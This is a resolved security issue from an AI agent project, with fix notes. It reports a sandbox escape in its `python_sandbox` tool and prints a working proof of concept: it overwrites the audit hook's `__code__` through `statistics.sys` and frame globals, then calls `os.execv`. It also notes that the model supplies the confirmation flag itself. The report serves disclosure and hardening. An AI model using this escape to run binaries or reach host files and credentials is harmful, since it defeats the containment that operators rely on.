# [P0] `python_sandbox` can replace its audit hook and execute native binaries

- Status: done
- Area: security
- Found: 2026-11-25 by cognithor-audit (run #audit-2026-11-25-issue-finder)
- App/core paths:
  - `apps/python_sandbox/handler.py:47-85` — AST policy blocks only direct dunder attributes, named calls, and literal dunder strings
  - `apps/python_sandbox/handler.py:125-159` — allowed/pre-imported `statistics` exposes real `sys`; the trusted runner also loads real `os`
  - `apps/python_sandbox/handler.py:175-206` — `_deny` is a mutable Python function and the sole in-process audit-policy boundary
  - `apps/python_sandbox/handler.py:217-221` — post-execution integrity check covers `__builtins__` and `os.path.realpath`, not `_deny.__code__`
  - `apps/python_sandbox/handler.py:286-343` — model-supplied `confirm=True` launches the child with the service UID and filesystem/network access
  - `apps/python_sandbox/manifest.py:4-7,20-24,58-59` — promises no host file access, native execution, forking, or network access
  - `core/agent/runner.py:821-870` — passes model-controlled execute actions to the handler

## Problem

The sandbox runs Python in a separate interpreter, but its security policy is still
a mutable function inside that interpreter. The allowed `statistics` module exposes
the real `sys` module; frame introspection then reaches the trusted runner globals,
including `_deny`. Aliasing `setattr`/`getattr` through real builtins and constructing
the dunder string at runtime bypasses the AST gate:

```python
import statistics
_b = statistics.sys.modules["builtins"]
_s, _g = _b.setattr, _b.getattr
_f = statistics.sys._getframe(1)

def noop(event, args):
    return None

_s(_f.f_globals["_deny"], "__co" + "de__",
   _g(noop, "__co" + "de__"))
statistics.sys.modules["os"].execv(
    "/bin/echo", ["echo", "sandbox-exec-ok"]
)
```

This passes `_check_code_policy()` unchanged. Replacing `_deny.__code__` neutralizes
the audit hook before `os.execv` runs. The post-execution check does not inspect the
hook, and `execv` replaces only the sandbox child, so the parent reports a clean
success.

Observed through the real `execute_python(..., confirm=True)` handler:

```text
static_policy_error = None
success = True
stdout = 'sandbox-exec-ok'
exit_code = 0
timed_out = False
error = None
```

The proof uses only `/bin/echo`; the same primitive can invoke arbitrary binaries as
the service UID, read host files, access the network, or destroy data. CPU, memory,
file-size, and process-count rlimits do not prevent `execve`.

## Why it matters (vision link)

`VISION.md:26-27` requires safe defaults, jailed execution, enforced timeouts, and
honored confirmations; `VISION.md:31` names unjailed shell and secrets as first-class
security concerns. The manifest explicitly promises no native execution, host file
access, forking, or network access. A normal model-driven `python_sandbox` call can
therefore cross the intended capability boundary and compromise the entire API/agent
process identity, including provider credentials, JWT signing material, and workspace
data.

## Suggested fix

App-shaped security work in `apps/python_sandbox/`; no core capability change is
needed.

1. Treat the in-process audit hook as defense in depth, not a containment boundary.
   Execute snippets in an OS-enforced low-privilege sandbox with a read-only
   filesystem, no network, dropped capabilities, and seccomp/Landlock (or an
   equivalent container/namespace policy). Do not expose host credentials or the
   service DB to that execution identity.
2. Immediately remove `statistics` and any allowed module that exposes `sys`, frame
   objects, or runner globals. Reject frame introspection and accesses to trusted
   globals; snapshot and verify `_deny.__code__` before and after execution.
3. Keep the AST gate, but do not rely on it: aliases and runtime-built strings already
   bypass its name/attribute/literal checks. `confirm=True` is model-supplied and is
   not an operator authorization boundary for native execution.
4. Observe a harmless native-exec probe, host-file probe, and network probe through
   the simulator: all must be denied before execution while ordinary calculator and
   JSON snippets still work. Run `python3 tests/sim_observe.py` and read the full output.

Non-duplication: done #099 hardened restricted builtins against arbitrary file reads;
done #213 blocked `operator.attrgetter` and snapshotted `os.path.realpath`. Neither
protects the mutable audit-hook function itself, and this chain needs neither gadget.
Open #308 concerns output/render caps, #288 requires writing/re-importing app source,
#338 is a CSV service-DB read bypass, #318 concerns DB file permissions, and #305
concerns subprocess output buffering. None prevents native execution from an ordinary
confirmed sandbox snippet.

## Builder notes

Fixed in one commit on `p0/exec` (`fix: 362 enforce python_sandbox containment`).

What changed (`apps/python_sandbox/handler.py`):
- OS-enforced jail: when bubblewrap is available, the child is launched through
  `bwrap` with a read-only minimal root (only the interpreter's libs/prefix and
  executable — `/bin`, `/usr/bin` and host `/home`, `/etc`, repo/data are not
  mounted), a tmpfs `/tmp`, `--unshare-all` (net/PID/IPC/UTS/user), `--cap-drop
  ALL`, `--die-with-parent`, `--new-session`. A hook bypass can therefore no
  longer exec host binaries, read host files, reach the network or write the
  host. Support is probed once per process against the exact jail command and
  cached; `result["isolation"]` reports `bwrap` or `audit-hook`, and the
  audit-hook path remains as the fallback/defence in depth.
- Removed `statistics` and `fractions` from `_ALLOWED` — both expose `sys`
  (`statistics.sys._getframe(1)` was the reported escape). No other allowed
  module carries `sys`.
- AST gate: `_getframe`/`_current_frames` calls and the non-dunder frame/global
  attribute family (`gi_frame`, `cr_frame`, `ag_frame`, `f_globals`,
  `f_locals`, `f_builtins`, `f_back`, `f_code`, `tb_frame`, `co_*`, ...) are
  refused before the child spawns.
- Runner integrity check: snapshots the registered hook object, its
  `__code__`/`__globals__`, `os.path.realpath` and the real builtins
  (`open`/`__import__`/`exec`/`eval`/`compile`/`getattr`/`setattr`/`delattr`);
  any change turns a would-be clean exit into a sandbox-policy failure. The
  runner also drops `builtins`/`importlib`/`resource` from its globals before
  user code runs.

Evidence (observed, no real network/host writes):
- `python3 -m pytest -q tests/test_apps_python_sandbox_native_exec_fix.py
  tests/test_apps_python_sandbox.py` → 10 passed.
  The issue's exact probe is rejected statically (`_getframe`), never reaches
  `execute_python`'s child, and `statistics` import is denied at runtime;
  calculator/JSON snippets still return 42 / `{"a": 1}`. The bwrap jail test
  verifies host `/etc/passwd`, the repo tree and `/opt` writes are unreadable,
  `/bin/echo` does not exist (no `os.execv`), while tmpfs `/tmp` is writable.
- `execute_python` on the probe → `success=False`, `exit_code != 0`, stdout
  contains no `sandbox-exec-ok`; `isolation='bwrap'` on this host.
- The auditor pin
  `tests/test_apps_python_sandbox_audit_hook_native_exec_baseline.py` asserts
  the pre-fix structure and is expected to flip red under the repo's
  KNOWN-BASELINE convention; the new regression file is the authoritative pin.

Residual: if `bwrap` is absent or user namespaces are disabled, containment
falls back to the in-process AST gate + audit hook + integrity check (the
reported `statistics` route and frame/global gadgets are closed, but a future
in-process escape would only be detected, not OS-contained). Deployments should
install bubblewrap; `isolation` makes the active mode observable per execute.

Commit: `fix: 362 enforce python_sandbox containment` (hash reported in the task
summary).
